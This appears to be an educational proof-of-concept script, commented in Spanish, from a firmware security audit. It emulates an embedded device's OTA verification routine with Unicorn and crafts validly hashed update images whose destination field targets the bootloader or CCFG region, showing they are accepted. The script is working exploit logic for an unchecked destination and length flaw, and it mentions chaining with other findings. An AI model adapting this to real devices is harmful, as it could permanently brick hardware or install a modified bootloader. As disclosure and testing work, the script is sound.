#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC educativa F-02 / V-2 — Copia OTA del BIM sin validación de destino ni longitud
#
# Qué demuestra (EMULACIÓN Unicorn, sin hardware ni radio):
#   El camino de aceptación OTA (código REAL `app_ota_image_verify_and_reset`, 0x4948) NO acota el
#   campo `dst` (ni `len`) del registro de arranque: acepta imágenes cuyo destino apunta FUERA de la
#   región de la app — al propio BIM (0x1E000) o al CCFG — y escribe el registro OTA pendiente
#   (magic 0x66886688 @0x1D600) con ese `dst`/`len`. El BIM, en el siguiente arranque, copia
#   `len` bytes de `src` a `dst` siguiendo el registro, SIN comprobar el rango -> sobrescribe el
#   propio gestor de arranque o el CCFG (bricking persistente / bootloader modificado).
#
#   El PoC fabrica imágenes válidas (MD5 correcto) con `dst` malicioso y comprueba que 0x4948 las
#   ACEPTA, mostrando el registro resultante. No escribe flash real ni transmite nada.
#
# No es un arma: corre en emulación sobre un dump NO aprovisionado; la imagen solo sería aceptada
#   por un equipo con la clave ficticia usada, no contra unidades de campo.
#
# Uso:  flash_original.bin/rom_original.bin/ram_original.bin en el cwd;  python3 ota_f02_poc.py
import struct, hashlib
from unicorn import *
from unicorn.arm_const import *

flash = bytearray(open("flash_original.bin", "rb").read())
rom   = open("rom_original.bin", "rb").read()
ram0  = open("ram_original.bin", "rb").read()

VERIFY   = 0x4948       # app_ota_image_verify_and_reset()
STAGING  = 0xF000
REC_RAM  = 0x20002B70   # registro bim_ota_record_t en RAM
FLASHWR  = 0xCB28       # escribe el registro a 0x1D600
RESET_FN = 0xDA18       # reset (ruta ACEPTADA)
ERASE_FN = 0xD874       # borra imagen (ruta RECHAZADA)
NODE_ID_PTR = 0x20002C24
SENTINEL = 0xFFFFFFF0

NODE_ID = ram0[NODE_ID_PTR - 0x20000000: NODE_ID_PTR - 0x20000000 + 4]

# zonas que un atacante querría pisar y que NO son la región de la app
BIM_BASE  = 0x1E000     # gestor de arranque (F-02: objetivo de sobrescritura)
CCFG_BASE = 0x1FFA8     # Customer Configuration (al final de la flash)

def crc16_ccitt(data, crc=0):
    for b in data:
        crc ^= b << 8
        for _ in range(8):
            crc = ((crc << 1) ^ 0x1021) & 0xFFFF if (crc & 0x8000) else (crc << 1) & 0xFFFF
    return crc

def build_image(payload, dst, node_id, ln=None, flag=0x01, typ=0x01):
    """imagen @0xF000: MD5[16] | 00 00 | flag | type | N | ids[4N] | dst,0,len,crc16 | payload
       `ln` permite declarar una longitud distinta de len(payload) (demostrar que tampoco se valida)."""
    N = 1
    length = len(payload) if ln is None else ln
    meta = struct.pack("<IIIH", dst, 0, length, crc16_ccitt(payload))
    tail = bytes([0x00, 0x00, flag, typ, N])
    hashed = tail + node_id + meta + payload
    return hashlib.md5(hashed).digest() + hashed

def new_uc():
    uc = Uc(UC_ARCH_ARM, UC_MODE_THUMB)
    def mmap(a, sz): uc.mem_map(a, (sz + 0xFFF) & ~0xFFF)
    mmap(0, len(flash));         uc.mem_write(0, bytes(flash))
    mmap(0x10000000, len(rom));  uc.mem_write(0x10000000, rom)
    mmap(0x11000000, 0x2000)
    mmap(0x20000000, len(ram0)); uc.mem_write(0x20000000, ram0)
    return uc

def run_verify(image, label):
    uc = new_uc()
    uc.mem_write(STAGING, image)
    out = {"accepted": False, "rejected": False, "record": None}
    def hook(uc, addr, size, ud):
        if addr == FLASHWR:
            out["record"] = bytes(uc.mem_read(REC_RAM, 19))
            uc.reg_write(UC_ARM_REG_R0, 0); uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR) | 1); return
        if addr == RESET_FN:
            out["accepted"] = True; uc.emu_stop(); return
        if addr == ERASE_FN:
            out["rejected"] = True; uc.emu_stop(); return
    uc.hook_add(UC_HOOK_CODE, hook)
    uc.reg_write(UC_ARM_REG_SP, 0x20004C00)
    uc.reg_write(UC_ARM_REG_LR, SENTINEL)
    try:
        uc.emu_start(VERIFY | 1, 0, count=5_000_000)
    except UcError as e:
        if not (out["accepted"] or out["rejected"]):
            print("  [UcError] %s pc=%#x" % (e, uc.reg_read(UC_ARM_REG_PC)))
    verdict = ("ACEPTADA" if out["accepted"] else "RECHAZADA" if out["rejected"] else "indeterminado")
    line = "  %-46s -> %s" % (label, verdict)
    if out["record"]:
        crc16, magic, src, dst, ln = struct.unpack("<HIIII", out["record"][:18])
        line += "\n       registro @0x1D600: magic=%#010x src=%#010x dst=%#010x len=%d" % (magic, src, dst, ln)
    print(line)
    return out

payload = b"POC-F02: carga que el BIM copiaria a un destino arbitrario.\x00"
payload += b"\x00" * ((16 - len(payload) % 16) % 16)

print("=" * 80)
print("PoC F-02 / V-2  -  OTA del BIM sin validar destino/longitud (emulación)")
print("  id de nodo exigido:", NODE_ID.hex(), "   payload=%d B" % len(payload))
print("=" * 80)
run_verify(build_image(payload, 0x00000000, NODE_ID), "dst = 0x00000000 (región app, línea base)")
run_verify(build_image(payload, BIM_BASE,   NODE_ID), "dst = 0x1E000 (BIM: sobrescribe el bootloader)")
run_verify(build_image(payload, CCFG_BASE,  NODE_ID), "dst = 0x1FFA8 (CCFG)")
print("=" * 80)
print("RESULT: el verify acepta `dst`/`len` arbitrarios y los traslada al registro OTA que el BIM")
print("obedece. No hay validación de rango de destino ni de longitud (F-02/V-2): un registro con")
print("dst=0x1E000 hace que el BIM se sobrescriba a sí mismo = bricking / bootloader modificado.")
print("Encadena con F-01 (forjar el registro con la clave) o F-03 (escribirlo por OTA).")
